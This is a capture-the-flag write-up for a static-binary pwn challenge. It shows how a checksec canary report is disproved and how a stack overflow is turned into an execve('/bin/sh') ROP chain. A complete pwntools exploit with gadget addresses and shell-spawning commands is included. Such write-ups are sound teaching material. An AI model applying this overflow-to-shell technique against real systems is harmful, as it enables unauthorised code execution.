---
title: no win
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  Statically linked binary with an unchecked read and no win function. checksec reports a canary, but that is a false positive from static libc symbols; main returns through a bare leave; ret, so the intended path is ROP to execve("/bin/sh").
summary: N0v4CTF 2026 · static ROP to execve, no win function to call
solver: w6rst
points: 500
files:
  - no-win
  - chall.c
checksec:
  relro: Partial
  canary: true
  nx: true
  pie: false
  rpath: none
  runpath: none
  fortify: false
---

## Challenge Analysis

The binary is `EXEC` (no PIE), statically linked, NX enabled, partial RELRO. The source is included:

<div class="code">
<pre><code><span class="k">int</span> main(<span class="k">void</span>) {
    <span class="k">char</span> buf[<span class="n">64</span>];
    setvbuf(stdout, <span class="k">NULL</span>, _IONBF, <span class="n">0</span>);
    puts(<span class="s">"no win(), so good luck"</span>);
    printf(<span class="s">"&gt; "</span>);
    read(STDIN_FILENO, buf, <span class="n">512</span>);
    <span class="k">return</span> <span class="n">0</span>;
}</code></pre>
</div>

The disassembly of the epilogue is the key:

<div class="code">
<pre><code>401952  lea rax, [rbp-0x40]
401956  mov edx, 0x200
40195e  mov edi, 0
401963  call __libc_read
401968  mov eax, 0
40196d  leave
40196e  ret</code></pre>
</div>

There is **no** `mov rax, fs:0x28` / `xor` / `__stack_chk_fail` sequence. `checksec` reports "Canary: True" only because the statically linked libc contains those symbols and strings; the detection is a heuristic, and the disassembly disproves it. That is why this seems hard at first and turns out to be a plain overflow.

Because it is static, the binary carries a huge amount of code, but a gadget scan showed the usual `pop rdi; ret` is absent.

## Vulnerability

`read(0, rbp-0x40, 0x200)` writes 512 bytes into a 64-byte buffer with no canary, so the saved return address at `rbp+8` is reachable at offset `0x48`.

There is no `win()`, no `system` import, and no libc to leak — the challenge is explicitly "make your own way out", i.e. build a syscall-oriented ROP chain from what the binary contains.

## Exploitation

Available gadgets were recovered by scanning executable segments with capstone (ROPgadget was not installed, and pwntools' `ROP()` missed them):

<div class="code">
<pre><code>pop rdi; pop rbp; ret          0x402128
pop rsi; pop r15; pop rbp; ret 0x402126
pop rdx; ret                   0x413210
pop rax; ret                   0x427eeb
syscall; ret                   0x410f46
read                           0x41feb0</code></pre>
</div>

Chain:

1. `read(0, .bss, 8)` — load the string `/bin/sh` into writable memory. The extra pops after `rdi`/`rsi` are simply filler.
2. `execve(.bss, NULL, NULL)` — `rax = 59`, `rdi` = pointer to `/bin/sh`, `rsi = rdx = 0`, then `syscall`.

After the chain returns into the shell, the second `send` provides the `/bin/sh` bytes (the stage-1 `read` consumes exactly 8 of them). A short sleep between sends keeps stage 2 from being swallowed by the first `read`.

Run `python3 exploit.py <host> <port> REMOTE` (add `GDB` for a debugger session):

<div class="code">
  <div class="code-cap">exploit.py</div>
<pre><code><span class="k">import</span> sys
<span class="k">from</span> pwn <span class="k">import</span> *
<!-- -->
<span class="k">def</span> start(argv=[], *a, **kw):
    <span class="k">if</span> args.GDB:
        <span class="k">return</span> gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    <span class="k">elif</span> args.REMOTE:
        <span class="k">return</span> remote(sys.argv[<span class="n">1</span>], int(sys.argv[<span class="n">2</span>]), *a, **kw)
    <span class="k">else</span>:
        <span class="k">return</span> process([exe] + argv, *a, **kw)
<!-- -->
gdbscript = <span class="s">'''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''</span>.format(**locals())
<!-- -->
exe = <span class="s">'./x/no-win/no-win'</span>
elf = context.binary = ELF(exe, checksec=<span class="k">False</span>)
context.terminal = [<span class="s">'tmux'</span>, <span class="s">'splitw'</span>, <span class="s">'-h'</span>]
context.log_level = <span class="s">'info'</span>   <span class="c"># 'debug' for packet tracing</span>
<!-- -->
<span class="k">def</span> logleak(name, val):  log.success(name+<span class="s">' = %#x'</span> % val)
<span class="k">def</span> loglibc(): log.success(<span class="s">'libc addr = %#x'</span> % libc.address)
<span class="k">def</span> logpie(): log.success(<span class="s">'pie addr = %#x'</span> % elf.address)
<span class="k">def</span> sa(delim,data): <span class="k">return</span> io.sendafter(delim,data)
<span class="k">def</span> sla(delim,line): <span class="k">return</span> io.sendlineafter(delim,line)
<span class="k">def</span> sl(line): <span class="k">return</span> io.sendline(line)
<!-- -->
<!-- -->
<span class="c"># ===========================================================</span>
<span class="c">#                    EXPLOIT GOES HERE</span>
<span class="c"># ===========================================================</span>
<!-- -->
<span class="c"># static binary, no canary despite checksec: main ends in leave; ret</span>
offset = <span class="n">0x48</span>
<!-- -->
POP_RDI_RBP = <span class="n">0x402128</span>
POP_RSI_R15_RBP = <span class="n">0x402126</span>
POP_RDX = <span class="n">0x413210</span>
POP_RAX = <span class="n">0x427eeb</span>
SYSCALL = <span class="n">0x410f46</span>
READ = <span class="n">0x41feb0</span>
BSS = elf.get_section_by_name(<span class="s">'.bss'</span>).header.sh_addr + <span class="n">0x400</span>
<!-- -->
chain = flat(
    POP_RDI_RBP, <span class="n">0</span>, <span class="n">0</span>,
    POP_RSI_R15_RBP, BSS, <span class="n">0</span>, <span class="n">0</span>,
    POP_RDX, <span class="n">8</span>,
    READ,
    POP_RDI_RBP, BSS, <span class="n">0</span>,
    POP_RSI_R15_RBP, <span class="n">0</span>, <span class="n">0</span>, <span class="n">0</span>,
    POP_RDX, <span class="n">0</span>,
    POP_RAX, <span class="n">59</span>,
    SYSCALL,
)
<!-- -->
io = start()
<!-- -->
sa(b<span class="s">'&gt; '</span>, flat(b<span class="s">'A'</span> * offset, chain))
sleep(<span class="n">0</span>.<span class="n">2</span>)
sl(b<span class="s">'/bin/sh\x00'</span>)
sleep(<span class="n">0</span>.<span class="n">3</span>)
sl(b<span class="s">'cat flag.txt'</span>)
<!-- -->
io.interactive()</code></pre>
</div>
